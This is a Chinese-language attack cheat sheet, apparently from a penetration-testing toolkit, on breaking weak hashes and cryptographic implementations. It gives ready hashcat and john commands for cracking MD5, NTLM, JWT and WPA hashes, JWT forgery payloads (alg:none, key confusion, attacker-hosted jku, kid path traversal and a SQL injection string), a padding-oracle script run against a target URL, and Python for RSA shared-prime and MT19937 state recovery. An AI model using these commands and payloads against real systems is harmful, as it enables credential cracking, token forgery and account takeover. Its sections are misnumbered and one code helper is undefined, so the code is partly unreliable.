# 密码学实现缺陷与哈希破解（Crypto Attacks）

## 1. 弱哈希 / 口令破解

```bash
hashcat -m 0 hashes.txt wordlist.txt -r rules/best64.rule    # MD5
hashcat -m 1000 hashes.txt wordlist.txt -r rules/best64.rule # NTLM
hashcat -m 1800 hashes.txt wordlist.txt -r rules/best64.rule # sha512crypt
hashcat -m 16500 jwt.txt wordlist.txt                        # JWT HS256
hashcat -m 22000 wpa.hccapx wordlist.txt                     # WPA
```

- 模式速查：`hashcat --help | grep -iE "md5|sha|bcrypt|ntlm"`；
- 规则：best64，公司名/年份/键盘序/后缀 `!@#$`；
- 在线：`john --format=raw-md5 hashes.txt --wordlist=...`；
- 判据：`hashcat --show` 显示明文；撞到真实账号验证。

## 2. 共同缺陷

- **ECB 模式**：相同明文块 → 相同密文块；用两张图/两组明文对比可识别；
- **固定 IV / 空 IV**：首块可预测；
- **Padding Oracle**：服务端解密密文时的报错/时序差异可逐字节恢复；如 CBC: `padBuster.pl ciphertext iv`；
- **Length Extension**：`hash(secret || msg)` 用 MD5/SHA1 可被 `hashpump` 延长；
- **弱随机数**：时间种子 / `Math.random()` 预测（Mersenne Twister 624 个输出可还原状态）；
- **RSA**：小指数 + 无填充（`e=3`）可用 `gmpy2` 立方根恢复；共享素数（gcd 两个模数）；
- **JWT**：`alg: none`、HS256 用公钥当密钥、弱 secret 爆破。

## 3. JWT 伪造速查

1. 解 header/payload（base64url）；
2. `{"alg":"none","typ":"JWT"}` + 改 payload + 保留末尾 `.`；
3. HS256 弱密钥：`hashcat -m 16500 token.txt rockyou.txt`；
4. RS256→HS256 混淆：用服务器公钥作为 HMAC 密钥签名；
5. `kid` 注入（`../../dev/null`、SQL）、`jku`/`jwk` 指向自己的 JWKS。



## 5. 可执行脚本（crypto_attack.py）

`python tools/attacks/crypto_attack.py <mode> [args]` / `nv_attack tool=crypto args=[...]`

- `ecb-detect --file cipher.bin --block 16`：统计重复块，重复率 > 5% 判 ECB；输出 `ecb:true, dupBlocks, ratio`。
- `rsa-shared-primes --n1 <hex> --n2 <hex>`：`g=gcd(n1,n2)`；若 g>1，输出 `p=g`、`q=n1/g`、`d=pow(65537,-1,(p-1)*(q-1))`、`m=pow(c,d,n1)`。
- `rsa-small-e --n <int> --c <int> --e 3`：整数立方根恢复 `m`（无填充且 `m^e<n`）。
- `mt19937-clone --outputs 624 个 32 位输出（空格/逗号）`：未 tempered 逆变换恢复 624 个状态并预测下 5 个输出；实现 `untemper` 逐位反 `x ^= x>>11; x ^= (x<<7)&0x9d2c5680; x ^= (x<<15)&0xefc60000; x ^= x>>18`。
- `padding-oracle --url http://TARGET/pad --token-param ct --block 16 --token <hex>`：CBC 逐字节 256 枚举，通过响应状态/长度/错误文案判定 padding 合法，输出恢复明文。
- `length-extend-md5 --orig <hex> --orig-len N --append data`：MD5 长度扩展，输出 `new_hash` 与 `new_message`（hex/URL 编码）；SHA1 用 `hashpump`。

## 6. 示例：RSA 共享素数

```python
from math import gcd
g = gcd(n1, n2)
if g > 1:
    p, q = g, n1 // g
    phi = (p - 1) * (q - 1)
    d = pow(65537, -1, phi)
    m = pow(c, d, n1)
    print(pow(m, 1, n1).to_bytes((m.bit_length()+7)//8, 'big'))
```

## 7. 示例：MT19937 状态恢复（要点）

```python
def unshift_right_xor(y, shift):
    x = y
    for _ in range(5):
        x = y ^ (x >> shift)
    return x & 0xffffffff
def untemper(y):
    y = unshift_right_xor(y, 18)
    y = unshift_left_xor_mask(y, 15, 0xefc60000)
    y = unshift_left_xor_mask(y, 7, 0x9d2c5680)
    y = unshift_right_xor(y, 11)
    return y
```
恢复 624 个状态后按 MT19937 twist 计算下一组 227 个输出；`random.Random().getrandbits(32)` 连续 624 个输出即可喂入。

## 8. JWT 扩展用例

- `alg:none`：header/payload base64url 后用两个点结尾；
- HS256 公钥混淆：从 `https://TARGET/.well-known/jwks.json` 或 TLS 证书导出公钥 PEM 作为 HMAC secret；
- `jku`/`jwk` 注入：在攻击者域名托管 JWKS，header 的 `jku` 指向它；服务端未限制来源即接受；
- `kid` 路径遍历：`kid=../../../../dev/null` 使密钥为空；或 SQL 注入 `kid=' union select 'secret'--`。

## 4. 判据

- 伪造 token 被服务端接受（200 + 管理员字段）；
- 解出的明文/签名一致（对照已知明文）；
- 恢复的明文能登录或解出下一层内容。
